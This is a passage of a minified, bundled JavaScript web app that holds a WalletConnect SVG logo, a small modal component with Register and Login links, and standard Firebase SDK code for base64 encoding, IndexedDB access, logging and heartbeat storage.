L1217.06606,202.279192 L1217.06606,156.239757 C1217.06606,146.008771 1212.24288,140.162494 1202.6696,140.162494 C1193.09632,140.162494 1187.03081,147.178027 1187.03081,157.335934 L1187.03081,202.279192 L1165.69189,202.279192 Z M1287.07523,138.043218 C1277.72119,138.043218 1270.99797,145.13183 1270.26718,154.924344 L1303.51789,154.924344 C1303.07941,144.912594 1296.57543,138.043218 1287.07523,138.043218 Z M1303.8102,178.309455 L1323.39523,178.309455 C1321.05672,193.655933 1307.02565,203.959997 1287.65986,203.959997 C1263.54396,203.959997 1249.07443,188.54044 1249.07443,163.474525 C1249.07443,138.481689 1263.69012,122.258269 1286.85599,122.258269 C1309.65648,122.258269 1324.05293,137.677826 1324.05293,161.501407 L1324.05293,168.00539 L1270.04795,168.00539 L1270.04795,169.320803 C1270.04795,180.501809 1277.13656,188.175048 1288.02525,188.175048 C1295.84465,188.175048 1301.83708,184.301889 1303.8102,178.309455 Z M1406.19313,153.097383 L1386.38887,153.097383 C1385.14653,144.839516 1379.66565,138.993238 1370.89623,138.993238 C1360.37293,138.993238 1353.79587,147.908811 1353.79587,163.036055 C1353.79587,178.455611 1360.37293,187.225028 1370.96931,187.225028 C1379.51949,187.225028 1385.07346,182.109535 1386.38887,173.559354 L1406.26621,173.559354 C1405.17004,192.048207 1391.3582,203.959997 1370.75008,203.959997 C1347.14573,203.959997 1332.16464,188.613519 1332.16464,163.036055 C1332.16464,137.897061 1347.14573,122.258269 1370.60392,122.258269 C1391.79668,122.258269 1405.24311,135.339315 1406.19313,153.097383 Z M1422.2704,105.888692 L1443.60931,105.888692 L1443.60931,123.939074 L1458.07885,123.939074 L1458.07885,140.016337 L1443.60931,140.016337 L1443.60931,177.505591 C1443.60931,183.498026 1446.53245,186.348086 1452.8172,186.348086 C1454.71724,186.348086 1456.69036,186.201929 1458.00577,185.982694 L1458.00577,201.694565 C1455.81341,202.206114 1452.15949,202.571506 1447.84786,202.571506 C1429.43209,202.571506 1422.2704,196.432915 1422.2704,181.159515 L1422.2704,140.016337 L1411.23555,140.016337 L1411.23555,123.939074 L1422.2704,123.939074 L1422.2704,105.888692 Z" id="WalletConnect" fill="#3999FB"></path><path d="M79.4992542,46.5389641 C142.715504,-15.3550143 245.209294,-15.3550143 308.425541,46.5389641 L316.033719,53.9880033 C319.194531,57.0827021 319.194531,62.1002006 316.033719,65.1949006 L290.007661,90.6765804 C288.427255,92.2239311 285.86491,92.2239311 284.284504,90.6765804 L273.814748,80.4258162 C229.713513,37.2470301 158.211283,37.2470301 114.110047,80.4258162 L102.897805,91.4035389 C101.317397,92.9508883 98.755052,92.9508883 97.1746471,91.4035389 L71.1485898,65.9218591 C67.9877774,62.8271591 67.9877774,57.8096606 71.1485898,54.7149619 L79.4992542,46.5389641 Z M362.249885,99.2377722 L385.413126,121.916595 C388.573922,125.01128 388.573941,130.028748 385.413167,133.123453 L280.968512,235.385079 C277.807722,238.479801 272.683033,238.479836 269.522198,235.385159 C269.522185,235.385146 269.52217,235.385132 269.522157,235.385118 L195.393696,162.807065 C194.603493,162.03339 193.32232,162.03339 192.532117,162.807065 C192.532112,162.80707 192.532108,162.807076 192.532103,162.807079 L118.40522,235.385079 C115.24444,238.479809 110.119749,238.479861 106.958905,235.385192 C106.958887,235.385174 106.958867,235.385155 106.958847,235.385136 L2.51128675,133.12215 C-0.649524409,130.027451 -0.649524409,125.009953 2.51128675,121.915254 L25.6745697,99.2364692 C28.8353808,96.1417705 33.9600712,96.1417705 37.1208837,99.2364692 L111.250424,171.815537 C112.040627,172.589212 113.321798,172.589212 114.112002,171.815537 C114.112014,171.815525 114.112024,171.815514 114.112036,171.815505 L188.237861,99.2364692 C191.398601,96.1416993 196.523291,96.1415832 199.684176,99.2362107 C199.68422,99.2362542 199.684263,99.2362977 199.684307,99.2363413 L273.813749,171.815505 C274.603952,172.589179 275.885125,172.589179 276.675327,171.815505 L350.803571,99.2377722 C353.964384,96.1430722 359.089073,96.1430722 362.249885,99.2377722 Z" id="WalletConnect" fill="#3B99FC" fill-rule="nonzero"></path></g></g></svg>',
    1,
  ),
  yh = p(
    "svg",
    {
      stroke: "currentColor",
      fill: "none",
      "stroke-width": "0",
      viewBox: "0 0 24 24",
      "aria-hidden": "true",
      "font-size": "1.5rem",
      height: "1em",
      width: "1em",
      xmlns: "http://www.w3.org/2000/svg",
    },
    [
      p("path", {
        "stroke-linecap": "round",
        "stroke-linejoin": "round",
        "stroke-width": "2",
        d: "M6 18L18 6M6 6l12 12",
      }),
    ],
    -1,
  ),
  vh = [yh],
  xh = J(
    '<div class="modal-body">Registry</div><div class="modal-body">Docs</div><div class="modal-footer"><button class="modal-default-button justify-center bg-sky-600 flex py-2 rounded-lg text-white w-full iteem-center"> Register </button><div class="item-center mx-auto text-center py-3"> Have an account? <a href="" class="text-blue-500"> Login</a></div></div>',
    3,
  );
function Ch(e, t, r, n, o, i) {
  return (
    ee(),
    ue(
      Fe,
      null,
      [
        p("div", fh, [
          n2(e.$slots, "default"),
          p(
            "button",
            {
              type: "button",
              onClick: t[0] || (t[0] = (a) => (o.showModal = !o.showModal)),
              class:
                "text-gray-500 hover:text-gray-600 focus:outline-none focus:text-gray-600",
              "aria-label": "toggle menu",
            },
            uh,
          ),
        ]),
        o.showModal
          ? (ee(),
            ue("div", dh, [
              p("div", ph, [
                p("div", gh, [
                  p("div", mh, [
                    p("div", bh, [
                      wh,
                      p(
                        "button",
                        {
                          onClick: t[1] || (t[1] = (a) => (o.showModal = !1)),
                          class: "focus:bg-blue-100",
                        },
                        vh,
                      ),
                    ]),
                  ]),
                  xh,
                ]),
              ]),
            ]))
          : Pe("", !0),
      ],
      64,
    )
  );
}
var _h = Xt(ch, [["render", Ch]]);
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 *//**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const ol = function (e) {
    const t = [];
    let r = 0;
    for (let n = 0; n < e.length; n++) {
      let o = e.charCodeAt(n);
      o < 128
        ? (t[r++] = o)
        : o < 2048
          ? ((t[r++] = (o >> 6) | 192), (t[r++] = (o & 63) | 128))
          : (o & 64512) === 55296 &&
              n + 1 < e.length &&
              (e.charCodeAt(n + 1) & 64512) === 56320
            ? ((o = 65536 + ((o & 1023) << 10) + (e.charCodeAt(++n) & 1023)),
              (t[r++] = (o >> 18) | 240),
              (t[r++] = ((o >> 12) & 63) | 128),
              (t[r++] = ((o >> 6) & 63) | 128),
              (t[r++] = (o & 63) | 128))
            : ((t[r++] = (o >> 12) | 224),
              (t[r++] = ((o >> 6) & 63) | 128),
              (t[r++] = (o & 63) | 128));
    }
    return t;
  },
  Lh = function (e) {
    const t = [];
    let r = 0,
      n = 0;
    for (; r < e.length; ) {
      const o = e[r++];
      if (o < 128) t[n++] = String.fromCharCode(o);
      else if (o > 191 && o < 224) {
        const i = e[r++];
        t[n++] = String.fromCharCode(((o & 31) << 6) | (i & 63));
      } else if (o > 239 && o < 365) {
        const i = e[r++],
          a = e[r++],
          l = e[r++],
          c =
            (((o & 7) << 18) | ((i & 63) << 12) | ((a & 63) << 6) | (l & 63)) -
            65536;
        (t[n++] = String.fromCharCode(55296 + (c >> 10))),
          (t[n++] = String.fromCharCode(56320 + (c & 1023)));
      } else {
        const i = e[r++],
          a = e[r++];
        t[n++] = String.fromCharCode(
          ((o & 15) << 12) | ((i & 63) << 6) | (a & 63),
        );
      }
    }
    return t.join("");
  },
  kh = {
    byteToCharMap_: null,
    charToByteMap_: null,
    byteToCharMapWebSafe_: null,
    charToByteMapWebSafe_: null,
    ENCODED_VALS_BASE:
      "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
    get ENCODED_VALS() {
      return this.ENCODED_VALS_BASE + "+/=";
    },
    get ENCODED_VALS_WEBSAFE() {
      return this.ENCODED_VALS_BASE + "-_.";
    },
    HAS_NATIVE_SUPPORT: typeof atob == "function",
    encodeByteArray(e, t) {
      if (!Array.isArray(e))
        throw Error("encodeByteArray takes an array as a parameter");
      this.init_();
      const r = t ? this.byteToCharMapWebSafe_ : this.byteToCharMap_,
        n = [];
      for (let o = 0; o < e.length; o += 3) {
        const i = e[o],
          a = o + 1 < e.length,
          l = a ? e[o + 1] : 0,
          c = o + 2 < e.length,
          f = c ? e[o + 2] : 0,
          u = i >> 2,
          g = ((i & 3) << 4) | (l >> 4);
        let m = ((l & 15) << 2) | (f >> 6),
          x = f & 63;
        c || ((x = 64), a || (m = 64)), n.push(r[u], r[g], r[m], r[x]);
      }
      return n.join("");
    },
    encodeString(e, t) {
      return this.HAS_NATIVE_SUPPORT && !t
        ? btoa(e)
        : this.encodeByteArray(ol(e), t);
    },
    decodeString(e, t) {
      return this.HAS_NATIVE_SUPPORT && !t
        ? atob(e)
        : Lh(this.decodeStringToByteArray(e, t));
    },
    decodeStringToByteArray(e, t) {
      this.init_();
      const r = t ? this.charToByteMapWebSafe_ : this.charToByteMap_,
        n = [];
      for (let o = 0; o < e.length; ) {
        const i = r[e.charAt(o++)],
          l = o < e.length ? r[e.charAt(o)] : 0;
        ++o;
        const f = o < e.length ? r[e.charAt(o)] : 64;
        ++o;
        const g = o < e.length ? r[e.charAt(o)] : 64;
        if ((++o, i == null || l == null || f == null || g == null))
          throw new Eh();
        const m = (i << 2) | (l >> 4);
        if ((n.push(m), f !== 64)) {
          const x = ((l << 4) & 240) | (f >> 2);
          if ((n.push(x), g !== 64)) {
            const A = ((f << 6) & 192) | g;
            n.push(A);
          }
        }
      }
      return n;
    },
    init_() {
      if (!this.byteToCharMap_) {
        (this.byteToCharMap_ = {}),
          (this.charToByteMap_ = {}),
          (this.byteToCharMapWebSafe_ = {}),
          (this.charToByteMapWebSafe_ = {});
        for (let e = 0; e < this.ENCODED_VALS.length; e++)
          (this.byteToCharMap_[e] = this.ENCODED_VALS.charAt(e)),
            (this.charToByteMap_[this.byteToCharMap_[e]] = e),
            (this.byteToCharMapWebSafe_[e] =
              this.ENCODED_VALS_WEBSAFE.charAt(e)),
            (this.charToByteMapWebSafe_[this.byteToCharMapWebSafe_[e]] = e),
            e >= this.ENCODED_VALS_BASE.length &&
              ((this.charToByteMap_[this.ENCODED_VALS_WEBSAFE.charAt(e)] = e),
              (this.charToByteMapWebSafe_[this.ENCODED_VALS.charAt(e)] = e));
      }
    },
  };
class Eh extends Error {
  constructor() {
    super(...arguments);
    this.name = "DecodeBase64StringError";
  }
}
const Ah = function (e) {
    const t = ol(e);
    return kh.encodeByteArray(t, !0);
  },
  il = function (e) {
    return Ah(e).replace(/\./g, "");
  };
function Ih() {
  try {
    return typeof indexedDB == "object";
  } catch {
    return !1;
  }
}
function Sh() {
  return new Promise((e, t) => {
    try {
      let r = !0;
      const n = "validate-browser-context-for-indexeddb-analytics-module",
        o = self.indexedDB.open(n);
      (o.onsuccess = () => {
        o.result.close(), r || self.indexedDB.deleteDatabase(n), e(!0);
      }),
        (o.onupgradeneeded = () => {
          r = !1;
        }),
        (o.onerror = () => {
          var i;
          t(
            ((i = o.error) === null || i === void 0 ? void 0 : i.message) || "",
          );
        });
    } catch (r) {
      t(r);
    }
  });
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const Th = "FirebaseError";
class yr extends Error {
  constructor(t, r, n) {
    super(r);
    (this.code = t),
      (this.customData = n),
      (this.name = Th),
      Object.setPrototypeOf(this, yr.prototype),
      Error.captureStackTrace &&
        Error.captureStackTrace(this, sl.prototype.create);
  }
}
class sl {
  constructor(t, r, n) {
    (this.service = t), (this.serviceName = r), (this.errors = n);
  }
  create(t, ...r) {
    const n = r[0] || {},
      o = `${this.service}/${t}`,
      i = this.errors[t],
      a = i ? Mh(i, n) : "Error",
      l = `${this.serviceName}: ${a} (${o}).`;
    return new yr(o, l, n);
  }
}
function Mh(e, t) {
  return e.replace(Nh, (r, n) => {
    const o = t[n];
    return o != null ? String(o) : `<${n}?>`;
  });
}
const Nh = /\{\$([^}]+)}/g;
class jn {
  constructor(t, r, n) {
    (this.name = t),
      (this.instanceFactory = r),
      (this.type = n),
      (this.multipleInstances = !1),
      (this.serviceProps = {}),
      (this.instantiationMode = "LAZY"),
      (this.onInstanceCreated = null);
  }
  setInstantiationMode(t) {
    return (this.instantiationMode = t), this;
  }
  setMultipleInstances(t) {
    return (this.multipleInstances = t), this;
  }
  setServiceProps(t) {
    return (this.serviceProps = t), this;
  }
  setInstanceCreatedCallback(t) {
    return (this.onInstanceCreated = t), this;
  }
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ var se;
(function (e) {
  (e[(e.DEBUG = 0)] = "DEBUG"),
    (e[(e.VERBOSE = 1)] = "VERBOSE"),
    (e[(e.INFO = 2)] = "INFO"),
    (e[(e.WARN = 3)] = "WARN"),
    (e[(e.ERROR = 4)] = "ERROR"),
    (e[(e.SILENT = 5)] = "SILENT");
})(se || (se = {}));
const Rh = {
    debug: se.DEBUG,
    verbose: se.VERBOSE,
    info: se.INFO,
    warn: se.WARN,
    error: se.ERROR,
    silent: se.SILENT,
  },
  jh = se.INFO,
  Ph = {
    [se.DEBUG]: "log",
    [se.VERBOSE]: "log",
    [se.INFO]: "info",
    [se.WARN]: "warn",
    [se.ERROR]: "error",
  },
  Oh = (e, t, ...r) => {
    if (t < e.logLevel) return;
    const n = new Date().toISOString(),
      o = Ph[t];
    if (o) console[o](`[${n}]  ${e.name}:`, ...r);
    else
      throw new Error(
        `Attempted to log a message with an invalid logType (value: ${t})`,
      );
  };
class al {
  constructor(t) {
    (this.name = t),
      (this._logLevel = jh),
      (this._logHandler = Oh),
      (this._userLogHandler = null);
  }
  get logLevel() {
    return this._logLevel;
  }
  set logLevel(t) {
    if (!(t in se))
      throw new TypeError(`Invalid value "${t}" assigned to \`logLevel\``);
    this._logLevel = t;
  }
  setLogLevel(t) {
    this._logLevel = typeof t == "string" ? Rh[t] : t;
  }
  get logHandler() {
    return this._logHandler;
  }
  set logHandler(t) {
    if (typeof t != "function")
      throw new TypeError("Value assigned to `logHandler` must be a function");
    this._logHandler = t;
  }
  get userLogHandler() {
    return this._userLogHandler;
  }
  set userLogHandler(t) {
    this._userLogHandler = t;
  }
  debug(...t) {
    this._userLogHandler && this._userLogHandler(this, se.DEBUG, ...t),
      this._logHandler(this, se.DEBUG, ...t);
  }
  log(...t) {
    this._userLogHandler && this._userLogHandler(this, se.VERBOSE, ...t),
      this._logHandler(this, se.VERBOSE, ...t);
  }
  info(...t) {
    this._userLogHandler && this._userLogHandler(this, se.INFO, ...t),
      this._logHandler(this, se.INFO, ...t);
  }
  warn(...t) {
    this._userLogHandler && this._userLogHandler(this, se.WARN, ...t),
      this._logHandler(this, se.WARN, ...t);
  }
  error(...t) {
    this._userLogHandler && this._userLogHandler(this, se.ERROR, ...t),
      this._logHandler(this, se.ERROR, ...t);
  }
}
const Dh = (e, t) => t.some((r) => e instanceof r);
let a1, l1;
function Bh() {
  return (
    a1 ||
    (a1 = [IDBDatabase, IDBObjectStore, IDBIndex, IDBCursor, IDBTransaction])
  );
}
function Fh() {
  return (
    l1 ||
    (l1 = [
      IDBCursor.prototype.advance,
      IDBCursor.prototype.continue,
      IDBCursor.prototype.continuePrimaryKey,
    ])
  );
}
const ll = new WeakMap(),
  li = new WeakMap(),
  cl = new WeakMap(),
  Io = new WeakMap(),
  Zi = new WeakMap();
function Hh(e) {
  const t = new Promise((r, n) => {
    const o = () => {
        e.removeEventListener("success", i), e.removeEventListener("error", a);
      },
      i = () => {
        r(Rt(e.result)), o();
      },
      a = () => {
        n(e.error), o();
      };
    e.addEventListener("success", i), e.addEventListener("error", a);
  });
  return (
    t
      .then((r) => {
        r instanceof IDBCursor && ll.set(r, e);
      })
      .catch(() => {}),
    Zi.set(t, e),
    t
  );
}
function $h(e) {
  if (li.has(e)) return;
  const t = new Promise((r, n) => {
    const o = () => {
        e.removeEventListener("complete", i),
          e.removeEventListener("error", a),
          e.removeEventListener("abort", a);
      },
      i = () => {
        r(), o();
      },
      a = () => {
        n(e.error || new DOMException("AbortError", "AbortError")), o();
      };
    e.addEventListener("complete", i),
      e.addEventListener("error", a),
      e.addEventListener("abort", a);
  });
  li.set(e, t);
}
let ci = {
  get(e, t, r) {
    if (e instanceof IDBTransaction) {
      if (t === "done") return li.get(e);
      if (t === "objectStoreNames") return e.objectStoreNames || cl.get(e);
      if (t === "store")
        return r.objectStoreNames[1]
          ? void 0
          : r.objectStore(r.objectStoreNames[0]);
    }
    return Rt(e[t]);
  },
  set(e, t, r) {
    return (e[t] = r), !0;
  },
  has(e, t) {
    return e instanceof IDBTransaction && (t === "done" || t === "store")
      ? !0
      : t in e;
  },
};
function zh(e) {
  ci = e(ci);
}
function Uh(e) {
  return e === IDBDatabase.prototype.transaction &&
    !("objectStoreNames" in IDBTransaction.prototype)
    ? function (t, ...r) {
        const n = e.call(So(this), t, ...r);
        return cl.set(n, t.sort ? t.sort() : [t]), Rt(n);
      }
    : Fh().includes(e)
      ? function (...t) {
          return e.apply(So(this), t), Rt(ll.get(this));
        }
      : function (...t) {
          return Rt(e.apply(So(this), t));
        };
}
function Vh(e) {
  return typeof e == "function"
    ? Uh(e)
    : (e instanceof IDBTransaction && $h(e),
      Dh(e, Bh()) ? new Proxy(e, ci) : e);
}
function Rt(e) {
  if (e instanceof IDBRequest) return Hh(e);
  if (Io.has(e)) return Io.get(e);
  const t = Vh(e);
  return t !== e && (Io.set(e, t), Zi.set(t, e)), t;
}
const So = (e) => Zi.get(e);
function Wh(e, t, { blocked: r, upgrade: n, blocking: o, terminated: i } = {}) {
  const a = indexedDB.open(e, t),
    l = Rt(a);
  return (
    n &&
      a.addEventListener("upgradeneeded", (c) => {
        n(Rt(a.result), c.oldVersion, c.newVersion, Rt(a.transaction), c);
      }),
    r && a.addEventListener("blocked", (c) => r(c.oldVersion, c.newVersion, c)),
    l
      .then((c) => {
        i && c.addEventListener("close", () => i()),
          o &&
            c.addEventListener("versionchange", (f) =>
              o(f.oldVersion, f.newVersion, f),
            );
      })
      .catch(() => {}),
    l
  );
}
const Kh = ["get", "getKey", "getAll", "getAllKeys", "count"],
  Zh = ["put", "add", "delete", "clear"],
  To = new Map();
function c1(e, t) {
  if (!(e instanceof IDBDatabase && !(t in e) && typeof t == "string")) return;
  if (To.get(t)) return To.get(t);
  const r = t.replace(/FromIndex$/, ""),
    n = t !== r,
    o = Zh.includes(r);
  if (
    !(r in (n ? IDBIndex : IDBObjectStore).prototype) ||
    !(o || Kh.includes(r))
  )
    return;
  const i = async function (a, ...l) {
    const c = this.transaction(a, o ? "readwrite" : "readonly");
    let f = c.store;
    return (
      n && (f = f.index(l.shift())),
      (await Promise.all([f[r](...l), o && c.done]))[0]
    );
  };
  return To.set(t, i), i;
}
zh((e) =>
  Ss(Is({}, e), {
    get: (t, r, n) => c1(t, r) || e.get(t, r, n),
    has: (t, r) => !!c1(t, r) || e.has(t, r),
  }),
);
/**
 * @license
 * Copyright 2019 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class qh {
  constructor(t) {
    this.container = t;
  }
  getPlatformInfoString() {
    return this.container
      .getProviders()
      .map((r) => {
        if (Gh(r)) {
          const n = r.getImmediate();
          return `${n.library}/${n.version}`;
        } else return null;
      })
      .filter((r) => r)
      .join(" ");
  }
}
function Gh(e) {
  const t = e.getComponent();
  return (t == null ? void 0 : t.type) === "VERSION";
}
const fi = "@firebase/app",
  f1 = "0.9.9";
/**
 * @license
 * Copyright 2019 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const Gt = new al("@firebase/app"),
  Xh = "@firebase/app-compat",
  Yh = "@firebase/analytics-compat",
  Jh = "@firebase/analytics",
  Qh = "@firebase/app-check-compat",
  e5 = "@firebase/app-check",
  t5 = "@firebase/auth",
  r5 = "@firebase/auth-compat",
  n5 = "@firebase/database",
  o5 = "@firebase/database-compat",
  i5 = "@firebase/functions",
  s5 = "@firebase/functions-compat",
  a5 = "@firebase/installations",
  l5 = "@firebase/installations-compat",
  c5 = "@firebase/messaging",
  f5 = "@firebase/messaging-compat",
  h5 = "@firebase/performance",
  u5 = "@firebase/performance-compat",
  d5 = "@firebase/remote-config",
  p5 = "@firebase/remote-config-compat",
  g5 = "@firebase/storage",
  m5 = "@firebase/storage-compat",
  b5 = "@firebase/firestore",
  w5 = "@firebase/firestore-compat",
  y5 = "firebase",
  v5 = "9.21.0",
  x5 = {
    [fi]: "fire-core",
    [Xh]: "fire-core-compat",
    [Jh]: "fire-analytics",
    [Yh]: "fire-analytics-compat",
    [e5]: "fire-app-check",
    [Qh]: "fire-app-check-compat",
    [t5]: "fire-auth",
    [r5]: "fire-auth-compat",
    [n5]: "fire-rtdb",
    [o5]: "fire-rtdb-compat",
    [i5]: "fire-fn",
    [s5]: "fire-fn-compat",
    [a5]: "fire-iid",
    [l5]: "fire-iid-compat",
    [c5]: "fire-fcm",
    [f5]: "fire-fcm-compat",
    [h5]: "fire-perf",
    [u5]: "fire-perf-compat",
    [d5]: "fire-rc",
    [p5]: "fire-rc-compat",
    [g5]: "fire-gcs",
    [m5]: "fire-gcs-compat",
    [b5]: "fire-fst",
    [w5]: "fire-fst-compat",
    "fire-js": "fire-js",
    [y5]: "fire-js-all",
  };
/**
 * @license
 * Copyright 2019 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const C5 = new Map(),
  h1 = new Map();
function _5(e, t) {
  try {
    e.container.addComponent(t);
  } catch (r) {
    Gt.debug(
      `Component ${t.name} failed to register with FirebaseApp ${e.name}`,
      r,
    );
  }
}
function Pn(e) {
  const t = e.name;
  if (h1.has(t))
    return (
      Gt.debug(`There were multiple attempts to register component ${t}.`), !1
    );
  h1.set(t, e);
  for (const r of C5.values()) _5(r, e);
  return !0;
}
/**
 * @license
 * Copyright 2019 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const L5 = {
    ["no-app"]:
      "No Firebase App '{$appName}' has been created - call Firebase App.initializeApp()",
    ["bad-app-name"]: "Illegal App name: '{$appName}",
    ["duplicate-app"]:
      "Firebase App named '{$appName}' already exists with different options or config",
    ["app-deleted"]: "Firebase App named '{$appName}' already deleted",
    ["no-options"]:
      "Need to provide options, when not being deployed to hosting via source.",
    ["invalid-app-argument"]:
      "firebase.{$appName}() takes either no argument or a Firebase App instance.",
    ["invalid-log-argument"]:
      "First argument to `onLog` must be null or a function.",
    ["idb-open"]:
      "Error thrown when opening IndexedDB. Original error: {$originalErrorMessage}.",
    ["idb-get"]:
      "Error thrown when reading from IndexedDB. Original error: {$originalErrorMessage}.",
    ["idb-set"]:
      "Error thrown when writing to IndexedDB. Original error: {$originalErrorMessage}.",
    ["idb-delete"]:
      "Error thrown when deleting from IndexedDB. Original error: {$originalErrorMessage}.",
  },
  qi = new sl("app", "Firebase", L5);
/**
 * @license
 * Copyright 2019 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const k5 = v5;
function fr(e, t, r) {
  var n;
  let o = (n = x5[e]) !== null && n !== void 0 ? n : e;
  r && (o += `-${r}`);
  const i = o.match(/\s|\//),
    a = t.match(/\s|\//);
  if (i || a) {
    const l = [`Unable to register library "${o}" with version "${t}":`];
    i &&
      l.push(
        `library name "${o}" contains illegal characters (whitespace or "/")`,
      ),
      i && a && l.push("and"),
      a &&
        l.push(
          `version name "${t}" contains illegal characters (whitespace or "/")`,
        ),
      Gt.warn(l.join(" "));
    return;
  }
  Pn(new jn(`${o}-version`, () => ({ library: o, version: t }), "VERSION"));
}
/**
 * @license
 * Copyright 2021 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const E5 = "firebase-heartbeat-database",
  A5 = 1,
  qr = "firebase-heartbeat-store";
let Mo = null;
function fl() {
  return (
    Mo ||
      (Mo = Wh(E5, A5, {
        upgrade: (e, t) => {
          switch (t) {
            case 0:
              e.createObjectStore(qr);
          }
        },
      }).catch((e) => {
        throw qi.create("idb-open", { originalErrorMessage: e.message });
      })),
    Mo
  );
}
async function I5(e) {
  try {
    return (await fl()).transaction(qr).objectStore(qr).get(hl(e));
  } catch (t) {
    if (t instanceof yr) Gt.warn(t.message);
    else {
      const r = qi.create("idb-get", {
        originalErrorMessage: t == null ? void 0 : t.message,
      });
      Gt.warn(r.message);
    }
  }
}
async function u1(e, t) {
  try {
    const n = (await fl()).transaction(qr, "readwrite");
    return await n.objectStore(qr).put(t, hl(e)), n.done;
  } catch (r) {
    if (r instanceof yr) Gt.warn(r.message);
    else {
      const n = qi.create("idb-set", {
        originalErrorMessage: r == null ? void 0 : r.message,
      });
      Gt.warn(n.message);
    }
  }
}
function hl(e) {
  return `${e.name}!${e.options.appId}`;
}
/**
 * @license
 * Copyright 2021 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const S5 = 1024,
  T5 = 30 * 24 * 60 * 60 * 1e3;
class M5 {
  constructor(t) {
    (this.container = t), (this._heartbeatsCache = null);
    const r = this.container.getProvider("app").getImmediate();
    (this._storage = new R5(r)),
      (this._heartbeatsCachePromise = this._storage
        .read()
        .then((n) => ((this._heartbeatsCache = n), n)));
  }
  async triggerHeartbeat() {
    const r = this.container
        .getProvider("platform-logger")
        .getImmediate()
        .getPlatformInfoString(),
      n = d1();
    if (
      (this._heartbeatsCache === null &&
        (this._heartbeatsCache = await this._heartbeatsCachePromise),
      !(
        this._heartbeatsCache.lastSentHeartbeatDate === n ||
        this._heartbeatsCache.heartbeats.some((o) => o.date === n)
      ))
    )
      return (
        this._heartbeatsCache.heartbeats.push({ date: n, agent: r }),
